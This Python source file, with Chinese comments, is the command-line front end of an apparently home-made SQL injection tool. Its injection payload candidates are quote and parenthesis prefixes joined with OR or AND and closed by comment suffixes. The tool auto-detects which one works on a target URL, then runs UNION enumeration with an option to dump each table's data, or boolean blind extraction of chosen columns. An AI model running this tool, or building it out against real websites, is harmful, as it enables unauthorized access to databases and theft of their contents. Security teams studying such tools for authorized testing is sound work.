"""
SQL 注入工具的命令行入口。

最少只需要一个 URL：
    python argpars.py -u "http://target/page?id=1"

默认行为（--mode auto）：
    给了 -D/--table-name 和 -C/--columns  → 走布尔盲注，猜数据
    没给                                  → 走 UNION 注入，枚举表名/列名

闭合方式（prefix/suffix/op）不传时，会依次尝试常见组合，自动选能探到判断标志的那一组；
也可以手动用 --prefix / --suffix / --op 指定。
"""

import argparse
import logging

from Bool_sqli import BoolSQLi
from sqli_blind import (
    DEFAULT_BODY_TYPE,
    DEFAULT_MAX_LENGTH,
    DEFAULT_METHOD,
    DEFAULT_SUFFIX,
    DEFAULT_TIMEOUT,
    SQLInjection,
    configure_logging,
)
from union_injection import unioninjection

# 自动探测闭合方式时的候选组合
PREFIX_CANDIDATES = (
    ("-1'", "OR", " -- "),
    ("1'", "AND", " -- "),
    ('-1"', "OR", " -- "),
    ('1"', "AND", " -- "),
    ("-1", "OR", " -- "),
    ("1", "AND", " -- "),
    ('-1")', "OR", " -- "),
    ("-1')", "or", " -- "),
    ("-1'))", "OR", " -- "),
    ('-1"))', "OR", " -- "),
    ("Pets'","OR"," -- ")
)


def key_value_pair(item):
    """把 KEY=VALUE 形式的参数解析成 (key, value)。"""
    if "=" not in item:
        raise argparse.ArgumentTypeError(f"应为 KEY=VALUE 形式，收到：{item}")
    key, value = item.split("=", 1)
    return key, value


def parse_args():
    """定义命令行选项：只有 -u 是必填。"""
    parser = argparse.ArgumentParser(description="SQL injection testing tool")

    parser.add_argument("-u", "--url", required=True, help="目标 URL")
    parser.add_argument(
        "-p",
        "--params-name",
        default=None,
        help="要注入的参数名；不传则自动从 URL 查询串或 POST 数据解析",
    )
    parser.add_argument(
        "--prefix", default=None, help="闭合前缀；不传则自动尝试常见写法"
    )
    parser.add_argument(
        "--suffix", default=None, help="注释后缀；不传则和自动探测的 prefix 配套使用"
    )
    parser.add_argument(
        "--op",
        default=None,
        choices=["and", "or"],
        help="连接词；不传则按 prefix 自动推断",
    )
    parser.add_argument(
        "-D", "--table-name", default=None, help="目标表名；传了就按布尔盲注猜数据"
    )
    parser.add_argument(
        "-C",
        "--columns",
        nargs="+",
        default=None,
        help="目标列名；传了就按布尔盲注猜数据",
    )
    parser.add_argument("--keyword", default=None, help="判断标志；不传则自动探测")
    parser.add_argument(
        "--timeout", type=int, default=DEFAULT_TIMEOUT, help="单次请求超时时间（秒）"
    )
    parser.add_argument(
        "--max-length", type=int, default=DEFAULT_MAX_LENGTH, help="最多猜解的字符数"
    )
    parser.add_argument(
        "-m", "--method", default=DEFAULT_METHOD, help="请求方法：GET / POST"
    )
    parser.add_argument(
        "-T",
        "--body-type",
        default=DEFAULT_BODY_TYPE,
        choices=["form", "json"],
        help="POST 请求体类型：form（默认）或 json",
    )
    parser.add_argument(
        "--extra",
        action="append",
        default=[],
        type=key_value_pair,
        metavar="KEY=VALUE",
        help="额外请求参数，可重复",
    )
    parser.add_argument(
        "--post-data",
        action="append",
        default=[],
        type=key_value_pair,
        metavar="KEY=VALUE",
        help="POST 数据（用于发现参数名），可重复",
    )
    parser.add_argument(
        "--mode",
        choices=["auto", "bool", "union"],
        default="auto",
        help="auto（默认）/ bool（布尔盲注）/ union（联合注入）",
    )
    parser.add_argument(
        "--dump",
        action="store_true",
        help="UNION 模式下继续把每张表的数据也取出来（默认只枚举结构）",
    )
    parser.add_argument(
        "--log-level",
        default="INFO",
        choices=["DEBUG", "INFO", "WARNING", "ERROR"],
        help="日志级别",
    )

    return parser.parse_args()


def detect_closing(url, args, extra_params, post_data):
    """依次尝试候选闭合方式，返回 (prefix, suffix, op, keyword)；全部失败返回 None。"""
    for prefix, operator, suffix in PREFIX_CANDIDATES:
        with SQLInjection(
            url=url,
            params_name=args.params_name,
            prefix=prefix,
            suffix=suffix,
            op=operator,
            method=args.method,
            body_type=args.body_type,
            timeout=args.timeout,
            post_data=post_data,
            extra_params=extra_params,
        ) as probe:
            keyword = probe.detect_keyword()
            if keyword:
                return prefix, suffix, operator, keyword
    return None


def main():
    args = parse_args()
    configure_logging(getattr(logging, args.log_level))

    extra_params = dict(args.extra)
    post_data = dict(args.post_data)

    keyword = args.keyword
    if args.prefix:
        prefix = args.prefix
        suffix = args.suffix if args.suffix is not None else DEFAULT_SUFFIX
        operator = (
            args.op.upper()
            if args.op
            else ("OR" if prefix.strip().startswith("-") else "AND")
        )
    else:
        detected = detect_closing(args.url, args, extra_params, post_data)
        if not detected:
            raise SystemExit(
                "无法自动识别闭合方式，请用 --prefix / --op / --suffix 手动指定"
            )
        prefix, suffix, operator, detected_keyword = detected
        keyword = keyword or detected_keyword
        logging.info(
            "自动识别到闭合方式：prefix=%s op=%s suffix=%r keyword=%r",
            prefix,
            operator,
            suffix,
            keyword,
        )

    common_options = dict(
        url=args.url,
        body_type=args.body_type,
        method=args.method,
        prefix=prefix,
        suffix=suffix,
        table_name=args.table_name,
        columns=args.columns,
        keyword=keyword,
        op=operator,
        params_name=args.params_name,
        post_data=post_data,
        timeout=args.timeout,
        max_length=args.max_length,
        extra_params=extra_params,
    )

    # auto：给了表名和列名就走布尔盲注，否则走 UNION 枚举
    use_boolean_blind = args.mode == "bool" or (
        args.mode == "auto" and args.table_name and args.columns
    )

    if not use_boolean_blind:
        with unioninjection(**common_options) as tool:
            result = tool.action(dump=args.dump)
        if result:
            print(result)
            return
        if not result and args.mode == "auto":
            logging.info("联合注入不可用，改用布尔盲注")
            with BoolSQLi(**common_options) as tool:
                print(tool.run())
            return
        if args.mode == "union":
            return
        raise SystemExit(
            "UNION 未取到数据；布尔盲注请提供 -D/--table-name 和 -C/--columns"
        )

    if not args.table_name or not args.columns:
        raise SystemExit("布尔盲注必须提供 -D/--table-name 和 -C/--columns")

    with BoolSQLi(**common_options) as tool:
        tool.detect_keyword()
        print(tool.blind_sql())


if __name__ == "__main__":
    main()
